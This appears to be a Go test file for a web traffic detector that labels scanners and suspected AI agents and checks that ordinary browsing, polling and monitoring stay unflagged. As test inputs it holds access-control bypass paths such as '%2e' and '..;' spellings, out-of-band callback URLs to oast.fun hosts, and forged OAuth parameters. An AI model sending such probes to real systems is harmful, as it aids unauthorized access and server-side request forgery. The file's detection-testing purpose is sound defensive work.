	requireSignal(t, a, signalClientBundleChain)
	// Reported as a scanner, which is below the level that wakes KYUU by default.
	if a.AgentScore != 35 || a.Label != LabelAutomatedScanner {
		t.Fatalf("got %+v", a)
	}
	guesses := []fieldReq{
		get(0, "/env.js", 404), get(2, "/assets/config.json", 200),
		get(6, "/api/account/settings", 401), get(8, "/api/admin/users", 403), get(10, "/api/billing/plans", 200),
	}
	requireSignal(t, lastAssessment(guesses), signalClientBundleChain)

	api := func(at float64, status int) []fieldReq {
		return []fieldReq{get(at, "/api/me", status), get(at, "/api/projects", status), get(at+1, "/api/flags", status), get(at+1, "/api/billing", status)}
	}
	devtools := append([]fieldReq{get(0, "/", 200), get(0, "/assets/app.css", 200), get(0, "/assets/app.js", 200), get(0, "/favicon.ico", 200),
		get(1, "/assets/app.js.map", 200), get(1, "/assets/vendor.js.map", 404)}, api(1, 200)...)
	// Without stylesheets the developer case cannot be told apart; the weak score must not raise a label, even
	// after sequential_discovery_chain counted /config.js as a configuration probe.
	noStyles := append([]fieldReq{get(0, "/", 200), get(0, "/assets/app.js", 200), get(1, "/assets/app.js.map", 200), get(1, "/config.js", 200)}, api(2, 200)...)
	if a := lastAssessment(noStyles); a.Label == LabelExperimentalAgentSuspected {
		t.Errorf("developer tools open on a site without stylesheets: %+v", a)
	}
	negative := map[string][]fieldReq{
		"single-page app start":      append([]fieldReq{get(0, "/", 200), get(0, "/env.js", 200)}, api(1, 200)...),
		"start with expired session": append([]fieldReq{get(0, "/", 304), get(0, "/env.js", 200)}, get(1, "/api/me", 401), get(1, "/api/projects", 401), get(1, "/api/flags", 401)),
		"developer tools open":       devtools,
		"error tracker":              {get(0, "/assets/app.js", 200), get(1, "/assets/app.js.map", 200)},
	}
	for name, reqs := range negative {
		if a := lastAssessment(reqs); hasSignal(a, signalClientBundleChain) || a.Label != LabelBackgroundProbe {
			t.Errorf("%s: %+v", name, a)
		}
	}
}

// ordinaryTraffic is the negative set of the field-report signals: no request in it may raise a label.
func ordinaryTraffic() map[string][]fieldReq {
	traffic := make(map[string][]fieldReq)

	var human []fieldReq
	for p := 0; p < 25; p++ {
		at := float64(p * 23)
		human = append(human, get(at, fmt.Sprintf("/articles/story-%c", 'a'+p), 200), get(at, "/assets/site.css", 200), get(at, "/assets/site.js", 304),
			get(at+1, fmt.Sprintf("/images/hero-%d.webp", p), 200), get(at+1, "/api/related", 200))
	}
	human = append(human, get(600, "/articles/moved-page", 404))
	traffic["human browsing"] = human

	var poll []fieldReq
	for i := 0; i < 300; i++ {
		poll = append(poll, get(float64(i), "/api/notifications", 200))
	}
	traffic["polling one endpoint every second"] = poll

	var expired []fieldReq
	for i := 0; i < 120; i++ {
		expired = append(expired, get(float64(i), "/api/notifications", 401))
	}
	traffic["polling after the session expired"] = expired

	var ci []fieldReq
	for i, target := range []string{"/health", "/api/version", "/api/items", "/api/items/1", "/api/orders", "/api/orders/7", "/api/search?q=a", "/api/cart",
		"/api/users/me", "/api/settings", "/api/reports", "/api/export", "/does-not-exist", "/robots.txt", "/sitemap.xml", "/api/version"} {
		status := 200
		if target == "/does-not-exist" {
			status = 404
		}
		r := get(float64(i), target, status)
		r.ua = "python-requests/2.32.3"
		ci = append(ci, r)
	}
	traffic["CI smoke test"] = ci

	var uptime []fieldReq
	for i := 0; i < 110; i++ {
		r := get(float64(i*60), []string{"/health", "/"}[i%2], 200)
		r.method, r.ua = http.MethodHead, "UptimeMonitor/2.0"
		uptime = append(uptime, r)
	}
	traffic["uptime monitor"] = uptime

	var mobile []fieldReq
	for i, at := range []float64{0, 1, 3, 7, 15, 31, 60, 90, 120, 150} {
		status := 503
		if i == 9 {
			status = 200
		}
		r := post(at, "/api/v1/sync", status)
		r.ua = "okhttp/4.12.0"
		mobile = append(mobile, r)
	}
	traffic["mobile client retrying"] = mobile

	traffic["two typing mistakes"] = []fieldReq{get(0, "/login", 200), post(8, "/login", 401), post(20, "/login", 401), post(35, "/login", 302), get(36, "/account", 200)}

	var limited []fieldReq
	for i := 0; i < 24; i++ {
		status := 200
		if i%5 == 4 {
			status = 403
		}
		limited = append(limited, get(float64(i*11), fmt.Sprintf("/workspace/area-%c", 'a'+i), status))
	}
	traffic["a few forbidden pages"] = limited

	traffic["page load with an expired session"] = []fieldReq{get(0, "/", 200), get(1, "/api/me", 401), get(1, "/api/projects", 401), get(1, "/api/flags", 401),
		get(2, "/api/billing", 401), get(2, "/api/notifications", 401), post(20, "/api/login", 200), get(21, "/api/me", 200)}
	return traffic
}

func TestOrdinaryTrafficRaisesNoLabel(t *testing.T) {
	quiet := []string{
		signalOffensiveToolHeader, signalForbiddenDiffFuzz, signalAuthPathVariantSweep, signalAccountRecoveryAbuse, signalForgedOAuthCallback,
		signalPathNormalization, signalAuthSuccessAfterFails, signalOOBCallbackInRequest, signalClientBundleChain,
	}
	for name, reqs := range ordinaryTraffic() {
		for i, a := range observeAll(reqs) {
			if a.Label != LabelBackgroundProbe {
				t.Errorf("%s, request %d (%s): %+v", name, i, reqs[i].target, a)
				break
			}
			if slices.ContainsFunc(a.Signals, func(s string) bool { return slices.Contains(quiet, s) }) {
				t.Errorf("%s, request %d: %+v", name, i, a)
				break
			}
		}
	}
}

// One source sends thousands of distinct huge requests: retained memory must follow the window, not the input.
func TestFieldSignalMemoryBounds(t *testing.T) {
	const (
		requests  = 3000
		pathBytes = 32 * 1024
	)
	det := NewCadenceDetector(DetectorConfig{ProductionAccessLogMode: true})
	heap := func() uint64 {
		runtime.GC()
		runtime.GC()
		var ms runtime.MemStats
		runtime.ReadMemStats(&ms)
		return ms.HeapAlloc
	}
	filler := strings.Repeat("x", pathBytes)
	before := heap()
	for i := 0; i < requests; i++ {
		// All request strings share one line, as in net/http and in the log parser.
		// Huge paths alternate with short paths before a huge query.
		tail, query := "/"+filler, filler[:1024]
		if i%2 == 1 {
			tail, query = "", filler
		}
		line := fmt.Sprintf("POST /sso/login/a%d%s?token=%d&code=AAAA&state=!!&u=http://a%d.oast.fun/%s host-%d", i, tail, i, i, query, i)
		target := line[5:strings.LastIndexByte(line, ' ')]
		path, _, _ := strings.Cut(target, "?")
		det.Observe(ProbeObservation{
			SourceIP:    testFieldSrc,
			Timestamp:   testFieldBase.Add(time.Duration(i) * 100 * time.Millisecond),
			Method:      line[:4],
			Path:        path,
			Host:        line[strings.LastIndexByte(line, ' ')+1:],
			ContentType: "application/graphql" + filler,
			UserAgent:   filler,
			StatusCode:  404,
			Markers:     InspectRequest(RequestInspection{RawTarget: target, Header: http.Header{"X-Artx-Key": {filler}}, Body: filler}),
		})
	}
	grown := int64(heap()) - int64(before)

	det.mu.Lock()
	defer det.mu.Unlock()
	win := det.sources[testFieldSrc]
	if len(win.events) > defaultDetectorMaxEventsPerIP || len(win.longEvents) > defaultMaxLongEventsPerIP {
		t.Fatalf("window holds %d and %d events", len(win.events), len(win.longEvents))
	}
	for _, ev := range win.longEvents {
		if len(ev.normalizedRoute) > maxDetectorRouteBytes || len(ev.host) > maxDetectorHostBytes || len(ev.method) > 16 || len(ev.contentTypeFamily) > 64 {
			t.Fatalf("unbounded event fields: %d %d %d %d", len(ev.normalizedRoute), len(ev.host), len(ev.method), len(ev.contentTypeFamily))
		}
	}
	// 320 events with a 256-byte route each, slice headroom and the replay keys stay well below 1 MiB.
	if limit := int64(1 << 20); grown > limit {
		t.Fatalf("detector retained %d bytes after %d requests of %d bytes, limit %d", grown, requests, pathBytes, limit)
	}
	runtime.KeepAlive(det)
}

// refusedRoute returns a route below /internal that this deployment refuses. Which ones exist depends on the seed.
func refusedRoute(t *testing.T, seed string) string {
	t.Helper()
	eng, err := NewEngine(EngineConfig{Isolation: IsolationOptions{AllowUnisolatedDevTest: true}, Seed: seed})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	for _, word := range []string{"users", "hosts", "nodes", "jobs", "keys", "queues", "regions", "releases", "tenants", "devices", "orders", "events"} {
		route := "/internal/" + word
		w := httptest.NewRecorder()
		eng.ServeHTTP(w, httptest.NewRequest(http.MethodGet, route, nil))
		if slices.Contains([]int{400, 401, 403, 422}, w.Code) {
			return route
		}
	}
	t.Fatal("no refused route below /internal")
	return ""
}

func TestEngineDerivesFieldMarkers(t *testing.T) {
	now := testFieldBase
	eng, err := NewEngine(EngineConfig{
		Isolation: IsolationOptions{AllowUnisolatedDevTest: true},
		Seed:      "field-marker-seed",
		Clock:     func() time.Time { return now },
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	send := func(method, target, body string, h map[string]string) TelemetryRecord {
		req := httptest.NewRequest(method, target, strings.NewReader(body))
		req.RemoteAddr = "198.51.100.41:40000"
		for k, v := range h {
			req.Header.Set(k, v)
		}
		eng.ServeHTTP(httptest.NewRecorder(), req)
		now = now.Add(2 * time.Second)
		recs := eng.RecentTelemetry()
		return recs[len(recs)-1]
	}
	refused := refusedRoute(t, "field-marker-seed")
	send(http.MethodGet, refused, "", nil)
	steps := []struct {
		rec    TelemetryRecord
		signal string
	}{
		{send(http.MethodGet, strings.Replace(refused, "/internal/", "/internal/%2e/", 1), "", nil), signalPathNormalization},
		{send(http.MethodGet, "/", "", map[string]string{"X-ARTX-KEY": "plain-key-value"}), signalOffensiveToolHeader},
		{send(http.MethodPost, "/api/import", `{"src":"https://ab12.oast.fun/a"}`, nil), signalOOBCallbackInRequest},
		{send(http.MethodGet, "/callback?code=AAAA&state=notvalidb64!!", "", nil), signalForgedOAuthCallback},
	}
	for _, s := range steps {
		if !slices.Contains(s.rec.Signals, s.signal) {
			t.Errorf("%s: missing in %v", s.signal, s.rec.Signals)
		}
		if raw, _ := json.Marshal(s.rec); strings.Contains(string(raw), "plain-key-value") {
			t.Errorf("header value stored in telemetry: %s", raw)
		}
	}
}

// Raw spellings must reach the detector through net/http, which decodes and Go clients clean them.
func TestEngineSeesRawTargetsOverHTTP(t *testing.T) {
	eng, err := NewEngine(EngineConfig{Isolation: IsolationOptions{AllowUnisolatedDevTest: true}, Seed: "raw-target-seed"})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	srv := httptest.NewServer(eng)
	defer srv.Close()
	send := func(target string) {
		t.Helper()
		conn, err := net.Dial("tcp", srv.Listener.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		defer func() { _ = conn.Close() }()
		_ = conn.SetDeadline(time.Now().Add(10 * time.Second))
		if _, err := fmt.Fprintf(conn, "GET %s HTTP/1.1\r\nHost: app.example.com\r\nConnection: close\r\n\r\n", target); err != nil {
			t.Fatal(err)
		}
		if _, err := io.Copy(io.Discard, conn); err != nil {
			t.Fatal(err)
		}
	}
	refused := refusedRoute(t, "raw-target-seed")
	send(refused)
	send("/public/..;" + refused)
	send(strings.Replace(refused, "/internal/", "/internal%2f", 1) + "?next=http%3A%2F%2Fq1.oast.fun")
	recs := eng.RecentTelemetry()
	if len(recs) != 3 {
		t.Fatalf("got %d records", len(recs))
	}
	if !slices.Contains(recs[1].Signals, signalPathNormalization) || !slices.Contains(recs[2].Signals, signalOOBCallbackInRequest) {
		t.Fatalf("signals: %v / %v", recs[1].Signals, recs[2].Signals)
	}
}

func BenchmarkObserveFullWindow(b *testing.B) {
	det := NewCadenceDetector(DetectorConfig{ProductionAccessLogMode: true})
	b.ReportAllocs()
	for i := 0; i < b.N; i++ {
		det.Observe(ProbeObservation{
			SourceIP: testFieldSrc, Timestamp: testFieldBase.Add(time.Duration(i) * time.Second), Method: "GET",
			Path: fmt.Sprintf("/api/orders/%d/sso", i), UserAgent: testBrowserUA, StatusCode: 403,
		})
	}
}

func BenchmarkInspectHostileRequest(b *testing.B) {
	target := "/" + strings.Repeat("%252e/", 1500) + "?" + strings.Repeat("a=%2568ttp%253a//x.y.z&", 3000)
	h := http.Header{}
	for i := 0; i < 80; i++ {
		h.Set(fmt.Sprintf("X-Filler-%d", i), strings.Repeat("a.b%2e", 700))
	}
	body := strings.Repeat("{\"u\":\"x.y.z\"}", 2000)
	b.ReportAllocs()
	for i := 0; i < b.N; i++ {
		InspectRequest(RequestInspection{RawTarget: target, Header: h, Body: body})
	}
}

func BenchmarkInspectOrdinaryRequest(b *testing.B) {
	h := http.Header{"User-Agent": {testBrowserUA}, "Accept": {"text/html"}, "Referer": {"https://app.example.com/catalog"}, "Cookie": {"sid=0f1e2d3c4b5a"}}
	b.ReportAllocs()
	for i := 0; i < b.N; i++ {
		InspectRequest(RequestInspection{RawTarget: "/api/orders/17/items?page=2&sort=asc", Host: "app.example.com", Header: h})
	}
}

// A client that repeats one failing request stays quiet; the same volume with a changing query or a long series
// of failing submissions does not.
func TestReconBurstSeparatesRetriesFromPayloadFuzzing(t *testing.T) {
	base := time.Date(2026, 4, 15, 9, 0, 0, 0, time.UTC)
	run := func(n int, method string, status int, target func(i int) string) bool {
		d := NewCadenceDetector(DetectorConfig{ProductionAccessLogMode: true})
		burst := false
		for i := 0; i < n; i++ {
			raw := target(i)
			path, _, _ := strings.Cut(raw, "?")
			a := d.Observe(ProbeObservation{
				SourceIP: "198.51.100.90", Timestamp: base.Add(time.Duration(i) * 2 * time.Second), Method: method, Path: path,
				StatusCode: status, UserAgent: "Mozilla/5.0", Markers: InspectRequest(RequestInspection{RawTarget: raw}),
			})
			for _, s := range a.Signals {
				burst = burst || s == "high_rate_recon_burst"
			}
		}
		return burst
	}
	same := func(int) string { return "/api/v1/search?q=shoes" }
	varied := func(i int) string { return "/api/v1/search?q=item" + strconv.Itoa(i) }
	for name, tc := range map[string]struct {
		n      int
		method string
		status int
		target func(int) string
		want   bool
	}{
		"identical GET against a broken backend": {60, "GET", 500, same, false},
		"polling after the session expired":      {60, "GET", 401, varied, false},
		"mobile client retrying a submission":    {10, "POST", 503, same, false},
		"changing query on a failing route":      {8, "GET", 500, varied, true},
		"long series of failing submissions":     {24, "POST", 500, same, true},
	} {
		if got := run(tc.n, tc.method, tc.status, tc.target); got != tc.want {
			t.Errorf("%s: high_rate_recon_burst = %v, want %v", name, got, tc.want)
		}
	}
}
